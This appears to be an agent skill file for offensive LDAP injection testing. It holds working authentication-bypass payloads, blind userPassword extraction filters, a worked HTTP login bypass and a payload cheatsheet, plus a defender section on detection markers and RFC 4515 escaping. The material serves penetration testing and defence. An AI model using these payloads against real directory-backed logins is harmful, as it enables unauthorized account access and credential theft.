---
name: offensive-ldap-injection
description: LDAP injection testing against directory-backed authentication and search (Active Directory, OpenLDAP, eDirectory) exposed through web apps. Covers LDAP search-filter metacharacter injection, authentication bypass via always-true filters and wildcard matching, blind attribute extraction by walking filters character by character, and distinguishing AND- vs OR-rooted filters. Use this when login, user lookup, group membership, or address-book search is backed by an LDAP directory, when usernames resolve to directory entries, or when a login form sits in front of a corporate directory. Trigger terms: LDAP injection, LDAPi, directory injection, search filter injection, Active Directory login bypass, wildcard auth bypass.
---

# Offensive LDAP Injection

LDAP injection occurs when user input is concatenated into an LDAP **search filter** without escaping the filter metacharacters. LDAP filters use prefix (Polish) notation — `(&(uid=alice)(status=active))` means "uid is alice AND status is active" — and the dangerous characters are `( ) & | ! * = \ /` plus the NUL byte. If you can inject these, you rewrite the boolean logic of the filter, bypass authentication, or turn a search box into a blind read oracle over directory attributes. The back ends are typically Active Directory, OpenLDAP, or eDirectory sitting behind a login, user search, or group-membership check.

## Quick Workflow

1. **Identify directory-backed sinks.** Login forms, "find a user" search, group/role lookups, address books. A tell is corporate SSO or a username that looks like a directory attribute (`sAMAccountName`, `cn`, `uid`).
2. **Confirm injection** with a single `*` and an unbalanced `)` — watch for "too many results", filter errors, or auth changes.
3. **Determine filter root** (AND vs OR) — it decides which bypass payload works.
4. **Bypass authentication** with wildcard or always-true injection.
5. **Blind-extract attributes** by appending filter clauses and reading present/absent signals.
6. **Record the raw injected filter fragment**; escaping is the fix and the detection key.

## Confirming and Shaping the Filter

Send a wildcard where a value goes. In a search context, `*` matches everything:

```
Search: alice   →  (cn=alice)
Search: *       →  (cn=*)            // returns every entry = injectable
Search: alice)  →  (cn=alice))       // extra paren = filter error / 500
```

An error or an "everything" result confirms the metacharacters reach the filter.

## Authentication Bypass

The payload depends on how the filter is rooted.

**OR-rooted or single-clause filter** — inject a wildcard to match any user, or close and tautologize:

```
Username: *)(uid=*))(|(uid=*
Username: admin)(&)        // (&) is the LDAP "absolute true" filter
Username: *                // matches first/any entry when the app binds as that result
```

**AND-rooted filter** `(&(uid=INPUT)(password=INPUT))` — comment out the password clause by injecting a wildcard and a trailing always-true, so the password term no longer constrains the match:

```
Username: admin)(uid=*))%00
Username: admin)(&)
Password: *                // if password is matched as an attribute rather than bound
```

The `(&)` and `(|)` "absolute true/false" filters (RFC 4526) are the cleanest always-true/always-false primitives when the grammar allows them.

## Blind Attribute Extraction

When nothing is reflected, append a boolean clause and read whether the entry still matches. This walks any readable attribute (e.g. a password hash attribute, a token, a description field) one character at a time.

```
(&(uid=admin)(userPassword=a*))     // true if value starts with 'a'
(&(uid=admin)(userPassword=ab*))    // extend on each hit
(&(uid=admin)(mail=*@internal.*))   // existence / pattern probes
```

Present-vs-absent in the response is your oracle; script the character walk with `*` as the trailing wildcard.

## Framework-Specific Sinks

The flaw is a filter built by string concatenation. Per stack:

- **PHP:** `ldap_search($conn, $base, "(uid=$user)")` — `$user` straight into the filter. Very common in legacy intranet auth.
- **Java / JNDI:** `new InitialDirContext(env)` then `ctx.search(base, "(uid=" + user + ")", controls)`; also Spring LDAP `LdapTemplate.search` with a hand-built filter string instead of `LdapQueryBuilder`.
- **Python / ldap3 / python-ldap:** `conn.search(base, '(uid={})'.format(user))` — f-string/format concatenation; safe when using parameterized `ldap.filter.escape_filter_chars`.
- **.NET:** `new DirectorySearcher("(uid=" + user + ")")` or `DirectoryEntry` with an interpolated `Filter`.
- **Node:** `ldapjs` client `search(base, {filter: '(uid=' + user + ')'})`.

A useful tell: AD-backed apps often filter on `sAMAccountName`/`userPrincipalName`; OpenLDAP on `uid`/`cn`. The attribute name tells you what to put before `)(`.

## Worked Example

Target: a Java/JNDI intranet login filtering `(&(uid=INPUT)(userPassword=INPUT))` (AND-rooted).

Baseline:

```http
POST /login HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded

uid=admin&password=wrong
```
```http
HTTP/1.1 200 OK

Login failed: invalid credentials
```

Inject the absolute-true filter so the password clause stops constraining the match:

```http
POST /login HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded

uid=admin)(%26)&password=x
```

Here `uid=admin)(&)` closes the `uid` term and appends `(&)` (RFC 4526 absolute-true), so the server-side filter becomes `(&(uid=admin)(&))` — matches the admin entry regardless of password:

```http
HTTP/1.1 302 Found
Location: /dashboard
Set-Cookie: JSESSIONID=...; HttpOnly

```

The redirect to `/dashboard` plus a session cookie confirms the bypass. `%26` is the URL-encoded `&`. Capture the raw filter fragment and the authenticated redirect as evidence.

## Detection / Defender View

LDAP filter metacharacters are rare in legitimate values, so request-side detection is high-signal.

**Request-side markers (attack-payload signal):**
- Parameters bound for a login/search containing unescaped filter metacharacters in suspicious combinations: `*)`, `)(`, `(|`, `(&`, `)(uid=*`, `)(cn=*`, `)(objectclass=*`, trailing `%00` / NUL.
- The literal always-true/false filters `(&)` and `(|)`.
- Wildcard-only values (`*`) submitted to fields that normally carry a full identifier.

**Response-side markers (review-tier, effects only):**
- LDAP error strings: `javax.naming.directory`, `LDAPException`, `com.sun.jndi.ldap`, `Protocol error`, `Invalid DN syntax`, `Bad search filter`, `operations error` (AD).
- A login or lookup that returns a session / full result set for a value containing filter metacharacters — a bypass-shaped event for human review.

**Defender fix:** escape per RFC 4515 (`\28 \29 \5c \2a \00` for `( ) \ * NUL`), use the directory API's built-in filter encoder, bind with a service account and a parameterized filter, and never interpolate raw input into the filter string.

## Engagement Cheatsheet

| Goal | Payload | Notes |
|---|---|---|
| Confirm injection | `*` then `)` | Everything / error |
| Always-true | `(&)` | RFC 4526 absolute true |
| Always-false | `(|)` | Useful as a control |
| OR bypass | `*)(uid=*))(|(uid=*` | Match any entry |
| AND bypass | `admin)(&)` or `admin)(uid=*))%00` | Neutralize 2nd clause |
| Blind read | `(&(uid=admin)(attr=a*))` | Char-walk with `*` |
| Fingerprint | JNDI/`LDAPException` in error | Confirms LDAP back end |

## Key References

- OWASP WSTG — Testing for LDAP Injection; OWASP LDAP Injection Prevention Cheat Sheet.
- RFC 4515 (String Representation of Search Filters) and RFC 4526 (Absolute True/False Filters).
- CWE-90: Improper Neutralization of Special Elements used in an LDAP Query.
- PortSwigger Web Security Academy — LDAP injection.

---
*Contributed by [Nullifidian](https://github.com/Nullifidian).*
